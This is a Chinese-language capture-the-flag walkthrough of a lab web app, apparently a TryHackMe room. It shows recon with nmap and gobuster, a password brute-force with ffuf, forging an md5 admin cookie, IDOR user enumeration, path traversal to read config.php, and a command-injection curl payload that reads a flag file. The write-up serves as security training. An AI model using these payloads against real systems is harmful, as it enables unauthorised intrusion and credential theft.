### 信息收集

#### **靶机概览**：
	**IP地址**：10.48.180.170 (随机分配)
	**攻击机**：kali（本地）
	**靶机提示**：已部署一个新的内部**支持运营平台**，以协助IT和服务台团队。该应用程序负责用户管理、内部 API 以及系统级操作。然而，安全并不是开发阶段的主要关注点。许多功能依赖用户控制的输入和较弱的信任边界。

==🟢你能否对平台进行渗透测试并提升访问权限以实现目标RCE在服务器上==？


#### Nmap扫描

```bash
# 只扫描常见端口，22以及80，嗅探服务，版本信息
sudo nmap -sV -O -sT --min-rate 5000 -p 22,80,443,3389,53 10.48.180.170

# 分两次扫描，以防万一，用tcp全端口扫描，防止漏掉一些关键信息 
sudo nmap -sV -O -sT --min-rate 5000 -p- 10.48.180.170
```
得到信息如下（精简）：
22端口与80端口都开启，80端口较为重要
```text
PORT      STATE    SERVICE VERSION
22/tcp    open     ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11 (Ubuntu Linux; protocol 2.0)
80/tcp    open     http    Apache httpd 2.4.58 ((Ubuntu))
35306/tcp filtered unknown
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
```

#### gobuster扫描隐藏目录以及网页信息

```bash
# 先扫描隐藏目录，小字典
gobuster dir -w /usr/share/wordlists/dirb/common.txt \  
 -u http://10.48.180.170/ \


# 扫描网页后缀
gobuster dir -w /usr/share/wordlists/dirb/common.txt \  
 -u http://10.48.180.170/ \
 -x php,zip,bak,html
```

得到如下信息：

| 名称            | 用途             |     |
| ------------- | -------------- | --- |
| info.php      | php网站信息        | 重要  |
| config.php    | 配置信息，可能需要登录    | 重要  |
| api.php       | api接口信息，可能需要登录 | 重要  |
| dashboard.php | 网站仪表板信息，需要登陆   | 中等  |
| skins.php     |                | 低   |
| layout.php    | 网站布局信息         | 低   |
以及访问根目录，得到提示，需要内部账号，api通道才能查看
得到email账号：
```text
help@support.thm
```

```text
# 目录信息
.hta                 (Status: 403) [Size: 278]
.htaccess            (Status: 403) [Size: 278]
.htpasswd            (Status: 403) [Size: 278]
includes             (Status: 301) [Size: 317] [--> http://10.48.180.170/includes/]
index.php            (Status: 200) [Size: 2591]
info.php             (Status: 200) [Size: 73310]
js                   (Status: 301) [Size: 311] [--> http://10.48.180.170/js/]
layout               (Status: 301) [Size: 315] [--> http://10.48.180.170/layout/]
skins                (Status: 301) [Size: 314] [--> http://10.48.180.170/skins/]

# 页面信息
.hta.bak             (Status: 403) [Size: 278]
.hta                 (Status: 403) [Size: 278]
.hta.html            (Status: 403) [Size: 278]
.hta.php             (Status: 403) [Size: 278]
.hta.zip             (Status: 403) [Size: 278]
.htaccess.php        (Status: 403) [Size: 278]
.htaccess.zip        (Status: 403) [Size: 278]
.htaccess.html       (Status: 403) [Size: 278]
.htpasswd            (Status: 403) [Size: 278]
.htpasswd.html       (Status: 403) [Size: 278]
.htpasswd.php        (Status: 403) [Size: 278]
.htpasswd.zip        (Status: 403) [Size: 278]
.htaccess            (Status: 403) [Size: 278]
.htaccess.bak        (Status: 403) [Size: 278]
.htpasswd.bak        (Status: 403) [Size: 278]

api.php              (Status: 302) [Size: 0] [--> index.php]
config.php           (Status: 200) [Size: 0]
dashboard.php        (Status: 302) [Size: 0] [--> index.php]
footer.php           (Status: 200) [Size: 1253]
includes             (Status: 301) [Size: 317] [--> http://10.48.180.170/includes/]
index.php            (Status: 200) [Size: 2591]
index.php            (Status: 200) [Size: 2591]
info.php             (Status: 200) [Size: 73310]
js                   (Status: 301) [Size: 311] [--> http://10.48.180.170/js/]
layout               (Status: 301) [Size: 315] [--> http://10.48.180.170/layout/]
```

#### ffuz爆破登录

经过访问，大部分都是需要登录，携带cookie才能正常访问
切入点：对ip/index.php或者ip/根目录进行密码爆破

```bash
# 大字典跑一下
ffuf -w /usr/share/wordlists/rockyou.txt:W1 \
-X POST \
-H "Content-Type: application/x-www-form-urlencoded" \
-d 'email=help@support.thm&password=W1' \
-u http://10.48.180.170/ \
-mc 302
```
得到信息：
```text
email：help@support.thm
password：snoopy
```
```text
________________________________________________

 :: Method           : POST
 :: URL              : http://10.48.180.170/
 :: Wordlist         : W1: /usr/share/wordlists/rockyou.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : email=help@support.thm&password=W1
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 302
________________________________________________

snoopy                  [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 205ms]
```

### 漏洞利用

登陆进去尝试访问了一下其他页面，可能是账号权限不足，跳转到根目录或者其他页面
#### 会话缺陷（垂直越权）

按F12，打开检查，查看cookie状态

![](./附件/support（官方标签：中等）-2026-12-09-23-15-33.png)

**我自己的踩坑点：**
	1、盲目修改了key的值，改成了admin，刷新没有任何作用，后面改了回来。
	2、修改值的数据，改成了true。思路是对的，但是无用，后面查询得知，这个是用网站用户为了防止小坏蛋搞破坏，用md5加密了，后面用md5加密true之后，刷新才成功

验证cookie的值
```bash
# 用md5加密false
echo -n 'false' | md5sum

# 得到md5值，与初次登陆的cookie一致
68934a3e9455fa72420237eb05902327   # 登录初始值
68934a3e9455fa72420237eb05902327   # 加密之后的
```

加密true
```bash
echo -n 'true' | md5sum

# 得到md5加密值
b326b5062b2f0e69046810717534cb09
```

#### IDOR（水平越权）

点击view api按钮
![](./附件/support（官方标签：中等）-2026-12-09-23-28-51.png)

提示：
这个登陆的用户是普通账户，这里存在会话缺陷认证漏洞，绕过之后发现提示访问id为3的用户，我们的目的是最终的admin，id为1的嫌疑很大。
![](./附件/support（官方标签：中等）-2026-12-09-23-29-22.png)
信息摘要：
```text
得到管理员的账号：
specialadmin@support.thm
密码暂定，还有个config.php这个页面可能存在密码或者其他账号信息
```

```json
# /user/1 的用户
# http://ip/user/1
{
    "email": "specialadmin@support.thm",
    "2FA": false,
    "admin": true
}

# /user/2 的用户
# http://ip/user/2
{
    "email": "IT@support.thm",
    "2FA": false,
    "admin": false
}

# /user/3 的用户
# http://ip/user/3

{
    "email": "help@support.thm",
    "2FA": false,
    "admin": false
}
```
#### LFI&路径穿越

回到dashboard.php页面，有一个小选项，点击一下，可以更换页面布局，URL地址上似乎有可切入点。
**我的初次尝试：**
	1、第一次是四层目录跳跃，无果，存在固有思维，当成读取/etc/passwd了，比较死板，后面记起来这是配置文件，不能用原有的去读取，尝试减少层级进行跳跃尝试。
	2、四层，五层，一层，二层，都尝试了一遍，都是未找到文件，但是信息收集的时候爆出来是有这个文件的，尝试去掉.php再去访问，页面有了小小的变化，打开源代码查看，得到了密码

```text
# 原URL地址
http://10.48.180.170/dashboard.php?skin=red

# 构造之后的URL payload
http://10.48.180.170/dashboard.php?skin=../config
```

得到信息：
**整合：**
```text
email：specialadmin@support.thm
password：support110
```
```php

<?php

$MASTER_PASSWORD = 'support@110';

$SITE_VER = '1.0';
$SITE_NAME = 'support_portal';
```
退出登录，用新得到的账户登录，发现密码错误。。。
埋的又一个坑：
	后面查询得知有些网站管理员为了安全，做的一个小巧思，加入一些奇奇怪怪的符号，混淆视听，这里删掉这个’@‘即可登录

**第一个flag（flag不能给你哦，动动手试试吧）**
THM{记得自己动手做一遍哦}

新发现，多了一个日期时间查询的，可能又是一个切入点

![](./附件/support（官方标签：中等）-2026-12-09-23-56-07.png)

尝试几次发现，URL没有任何变动，猜测是POST请求。调出F12，果然，是这样的。

![](./附件/support（官方标签：中等）-2026-12-09-23-57-51.png)

### 权限提升

#### RCE

F12调出来发现请求头里面的表单数据是：
```json
sys=“date”
```
携带cookie的数据是：
```json
{
	"请求 Cookie": {
		"isITUser": "b326b5062b2f0e69046810717534cb09",
		"PHPSESSID": "v5u8qgn4l98jbrib8cbga16kbs"
	}
}
```

构造payload：
```bash
# 这个会抛出源代码信息，需要仔细查找
curl -s -X POST \
-d 'sys=date;cat /home/ubuntu/user.txt' \
-b 'isITUser=b326b5062b2f0e69046810717534cb09;PHPSESSID=v5u8qgn4l98jbrib8cbga16kbs' \
-H 'Content-Type: application/x-www-form-urlencoded' \
http://10.48.180.170/dashboard.php

# 这个会把过多的东西过滤掉，只剩下flag，比较方便，选择使用即可
curl -s -X POST \
-d 'sys=date;cat /home/ubuntu/user.txt' \
-b 'isITUser=b326b5062b2f0e69046810717534cb09;PHPSESSID=v5u8qgn4l98jbrib8cbga16kbs' \
-H 'Content-Type: application/x-www-form-urlencoded' \
http://10.48.180.170/dashboard.php | grep THM
```

**得到第二个flag**

![](./附件/support（官方标签：中等）-2026-12-10-00-31-54.png)